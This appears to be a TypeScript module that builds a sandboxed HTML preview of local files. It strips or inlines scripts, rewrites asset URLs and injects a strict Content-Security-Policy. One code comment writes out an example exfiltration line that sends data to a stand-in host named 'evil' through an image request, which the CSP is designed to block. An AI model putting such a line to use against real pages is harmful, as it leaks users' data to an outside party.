import { isValidMachinePath, machinePathDirname, resolveMachinePath } from '@podium/model/browser'
import { ARTIFACT_PAGE_RUNTIME } from '@podium/protocol'

type ResolveAsset = (baseDir: string, value: string) => string | null

export interface StaticHtmlPreviewOptions {
  html: string
  fileDir: string
  resolveAsset: ResolveAsset
  readTextAsset: (absPath: string) => string | undefined
  /** Only after the reader pressed "Run scripts": a file on disk is arbitrary content
   *  (node_modules, fetched fixtures), not a deliverable. The iframe then grants allow-scripts
   *  (opaque origin — no app DOM, no cookies, no storage) and the CSP below blocks egress.
   *  An artifact is not built here at all; the server serves it (./artifact-view). */
  allowScripts?: boolean
  /** Origin serving the file's subresources; the only one the CSP admits. */
  assetOrigin?: string
}

/** Pinned subresources + no connect-src: a script may run, but it has nothing to phone home
 *  with. `img-src *` would reopen exfiltration via `new Image().src = 'https://evil/?'+data`. */
function interactiveCsp(assetOrigin: string | undefined): string {
  const subresource = [assetOrigin, 'data:', 'blob:'].filter(Boolean).join(' ')
  return [
    "default-src 'none'",
    "script-src 'unsafe-inline' 'unsafe-eval'",
    "style-src 'unsafe-inline'",
    `img-src ${subresource}`,
    `media-src ${subresource}`,
    `font-src ${[assetOrigin, 'data:'].filter(Boolean).join(' ')}`,
    "connect-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
  ].join('; ')
}

const REMOTE_OR_SPECIAL = /^(https?:|data:|blob:|mailto:|tel:|#|\/\/)/i

function shouldRewrite(value: string | null): value is string {
  return !!value && !REMOTE_OR_SPECIAL.test(value.trim())
}

function neutralizeLinkHrefsForParsing(html: string): string {
  return html.replace(/<link\b[^>]*>/gi, (tag) => tag.replace(/\bhref\s*=/i, 'data-podium-href='))
}

function setLinkHref(link: HTMLLinkElement, value: string): void {
  link.setAttribute('href', value)
  link.removeAttribute('data-podium-href')
}

/** Whether the page carries anything a static preview leaves out. */
export function htmlHasScripts(html: string): boolean {
  return /<script[\s>]/i.test(html) || /<[a-z][^>]*\son[a-z]+\s*=/i.test(html)
}

/** The page's own script files. Read as text and inlined like its styles: the sandboxed frame
 *  has no cookie to load them with. */
export function linkedScriptPaths(html: string, fileDir: string): string[] {
  const doc = new DOMParser().parseFromString(neutralizeLinkHrefsForParsing(html), 'text/html')
  const paths = new Set<string>()
  for (const script of Array.from(doc.querySelectorAll('script[src]'))) {
    const src = script.getAttribute('src')
    if (shouldRewrite(src) && isValidMachinePath(fileDir) && isValidMachinePath(src, fileDir))
      paths.add(resolveMachinePath(fileDir, src))
  }
  return Array.from(paths)
}

export function linkedStylesheetPathsForStaticHtml(html: string, fileDir: string): string[] {
  const parser = new DOMParser()
  const doc = parser.parseFromString(neutralizeLinkHrefsForParsing(html), 'text/html')
  const paths = new Set<string>()

  for (const link of Array.from(
    doc.querySelectorAll<HTMLLinkElement>('link[href], link[data-podium-href]'),
  )) {
    const href = link.getAttribute('data-podium-href') ?? link.getAttribute('href')
    if (!shouldRewrite(href) || !isValidMachinePath(fileDir) || !isValidMachinePath(href, fileDir))
      continue
    const rel = (link.getAttribute('rel') ?? '').toLowerCase()
    if (rel.split(/\s+/).includes('stylesheet')) paths.add(resolveMachinePath(fileDir, href))
  }

  return Array.from(paths)
}

export function rewriteCssUrls(css: string, baseDir: string, resolveAsset: ResolveAsset): string {
  return css.replace(/url\((['"]?)([^'")]+)\1\)/g, (full, quote: string, raw: string) => {
    const value = raw.trim()
    if (!shouldRewrite(value)) return full
    const next = resolveAsset(baseDir, value)
    return next ? `url(${quote}${next}${quote})` : full
  })
}

export function buildStaticHtmlPreview(opts: StaticHtmlPreviewOptions): string {
  const parser = new DOMParser()
  const doc = parser.parseFromString(neutralizeLinkHrefsForParsing(opts.html), 'text/html')

  if (opts.allowScripts) {
    const meta = doc.createElement('meta')
    meta.setAttribute('http-equiv', 'Content-Security-Policy')
    meta.setAttribute('content', interactiveCsp(opts.assetOrigin))
    const runtime = doc.createElement('script')
    runtime.textContent = ARTIFACT_PAGE_RUNTIME
    // First in <head>: a meta CSP only governs what follows it.
    doc.querySelector('head')?.prepend(meta, runtime)
    for (const script of Array.from(doc.querySelectorAll('script[src]'))) {
      const src = script.getAttribute('src')
      if (
        !shouldRewrite(src) ||
        !isValidMachinePath(opts.fileDir) ||
        !isValidMachinePath(src, opts.fileDir)
      )
        continue
      const text = opts.readTextAsset(resolveMachinePath(opts.fileDir, src))
      if (text === undefined) continue
      script.removeAttribute('src')
      // The parser of the frame ends a script at the first closing tag, wherever it stands.
      script.textContent = text.replace(/<\/(script)/gi, '<\\/$1')
    }
  } else {
    for (const script of Array.from(doc.querySelectorAll('script'))) script.remove()
    for (const el of Array.from(doc.querySelectorAll('*'))) {
      for (const attr of Array.from(el.attributes)) {
        if (attr.name.toLowerCase().startsWith('on')) el.removeAttribute(attr.name)
      }
    }
  }

  for (const el of Array.from(doc.querySelectorAll<HTMLElement>('[style]'))) {
    const style = el.getAttribute('style')
    if (style) el.setAttribute('style', rewriteCssUrls(style, opts.fileDir, opts.resolveAsset))
  }
  for (const style of Array.from(doc.querySelectorAll('style'))) {
    style.textContent = rewriteCssUrls(style.textContent ?? '', opts.fileDir, opts.resolveAsset)
  }

  for (const el of Array.from(
    doc.querySelectorAll<
      HTMLImageElement | HTMLSourceElement | HTMLAudioElement | HTMLVideoElement
    >('img[src], source[src], audio[src], video[src]'),
  )) {
    const value = el.getAttribute('src')
    if (shouldRewrite(value)) {
      const next = opts.resolveAsset(opts.fileDir, value)
      if (next) el.setAttribute('src', next)
    }
  }

  for (const video of Array.from(doc.querySelectorAll<HTMLVideoElement>('video[poster]'))) {
    const value = video.getAttribute('poster')
    if (shouldRewrite(value)) {
      const next = opts.resolveAsset(opts.fileDir, value)
      if (next) video.setAttribute('poster', next)
    }
  }

  for (const link of Array.from(
    doc.querySelectorAll<HTMLLinkElement>('link[href], link[data-podium-href]'),
  )) {
    const href = link.getAttribute('data-podium-href') ?? link.getAttribute('href')
    if (!href) continue
    if (
      !shouldRewrite(href) ||
      !isValidMachinePath(opts.fileDir) ||
      !isValidMachinePath(href, opts.fileDir)
    ) {
      setLinkHref(link, href)
      continue
    }
    const rel = (link.getAttribute('rel') ?? '').toLowerCase()
    const relParts = rel.split(/\s+/)

    if (relParts.includes('stylesheet')) {
      const cssPath = resolveMachinePath(opts.fileDir, href)
      const css = opts.readTextAsset(cssPath)
      if (css !== undefined) {
        const style = doc.createElement('style')
        style.setAttribute('data-podium-inlined-href', href)
        style.textContent = rewriteCssUrls(css, machinePathDirname(cssPath), opts.resolveAsset)
        link.replaceWith(style)
      } else {
        setLinkHref(link, opts.resolveAsset(opts.fileDir, href) ?? href)
      }
      continue
    }

    if (relParts.some((part) => part === 'icon' || part.endsWith('icon'))) {
      setLinkHref(link, opts.resolveAsset(opts.fileDir, href) ?? href)
      continue
    }

    setLinkHref(link, href)
  }

  return `<!doctype html>\n${doc.documentElement.outerHTML}`
}
